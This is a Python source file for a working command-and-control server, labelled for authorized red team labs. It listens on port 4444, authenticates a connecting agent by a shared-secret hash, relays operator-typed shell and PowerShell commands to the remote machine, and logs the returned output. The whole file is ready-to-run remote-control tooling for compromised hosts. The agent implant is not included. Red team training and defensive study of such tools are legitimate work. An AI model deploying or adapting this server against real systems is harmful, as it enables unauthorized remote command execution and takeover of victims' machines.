# c2_server.py
# Lightweight C2 server for authorized Red Team lab use only.
# Python 3.8+ | socket | stdlib only

import socket
import threading
import hashlib
import time
import os
from datetime import datetime

# ============== CONFIG ==============
HOST = "0.0.0.0"          # listen address
PORT = 4444               # listen port
SECRET = "lab-secret-change-me"   # shared secret (change this)
LOG_FILE = "c2_audit.log"
BUFFER = 4096
# ====================================

def log(msg: str):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{ts}] {msg}"
    print(line)
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(line + "\n")

def token_hash(secret: str) -> str:
    return hashlib.sha256(secret.encode()).hexdigest()

class C2Server:
    def __init__(self, host: str, port: int, secret: str):
        self.host = host
        self.port = port
        self.secret_hash = token_hash(secret)
        self.sock = None
        self.client = None
        self.addr = None
        self.lock = threading.Lock()
        self.running = True

    def start(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.host, self.port))
        self.sock.listen(1)
        log(f"C2 listening on {self.host}:{self.port}")
        log("Waiting for agent...")

        while self.running:
            try:
                self.client, self.addr = self.sock.accept()
                log(f"Connection from {self.addr[0]}:{self.addr[1]}")
                if not self._handshake():
                    log("Handshake failed — closing")
                    self.client.close()
                    self.client = None
                    continue
                log("Agent authenticated")
                self._command_loop()
            except Exception as e:
                log(f"Accept/loop error: {e}")
                time.sleep(1)

    def _handshake(self) -> bool:
        try:
            self.client.settimeout(10)
            data = self.client.recv(BUFFER).decode(errors="ignore").strip()
            if data == self.secret_hash:
                self.client.sendall(b"OK\n")
                self.client.settimeout(None)
                return True
            self.client.sendall(b"FAIL\n")
            return False
        except Exception as e:
            log(f"Handshake error: {e}")
            return False

    def _command_loop(self):
        while self.running and self.client:
            try:
                cmd = input("c2> ").strip()
                if not cmd:
                    continue
                if cmd.lower() in ("exit", "quit"):
                    log("Operator exit")
                    self.client.sendall(b"EXIT\n")
                    break
                if not (cmd.startswith("cmd ") or cmd.startswith("ps ")):
                    print("Use: cmd <command>  |  ps <command>")
                    continue

                with self.lock:
                    self.client.sendall((cmd + "\n").encode())
                    # receive until end marker
                    chunks = []
                    while True:
                        data = self.client.recv(BUFFER)
                        if not data:
                            raise ConnectionError("Agent disconnected")
                        text = data.decode(errors="replace")
                        if "<<<END>>>" in text:
                            text = text.replace("<<<END>>>", "")
                            chunks.append(text)
                            break
                        chunks.append(text)
                    output = "".join(chunks)
                    print(output, end="" if output.endswith("\n") else "\n")
                    log(f"CMD [{self.addr[0]}]: {cmd}")
                    if output.strip():
                        log(f"OUT: {output[:200].replace(chr(10), ' ')}...")
            except (ConnectionError, BrokenPipeError, OSError) as e:
                log(f"Agent dropped: {e}")
                break
            except KeyboardInterrupt:
                log("Keyboard interrupt — shutting down")
                self.running = False
                break
            except Exception as e:
                log(f"Command error: {e}")
                break

        if self.client:
            try:
                self.client.close()
            except Exception:
                pass
            self.client = None
            log("Agent session closed — waiting for reconnect...")

    def stop(self):
        self.running = False
        if self.client:
            try:
                self.client.close()
            except Exception:
                pass
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass

if __name__ == "__main__":
    print("=" * 50)
    print("  Lightweight C2 Server — LAB USE ONLY")
    print("  Authorized Red Team testing environment")
    print("=" * 50)
    print(f"Shared secret: {SECRET}")
    print("Commands: cmd <cmd>  |  ps <powershell>")
    print("Type exit to quit\n")

    srv = C2Server(HOST, PORT, SECRET)
    try:
        srv.start()
    except KeyboardInterrupt:
        print("\nShutting down...")
    finally:
        srv.stop()
        log("Server stopped")
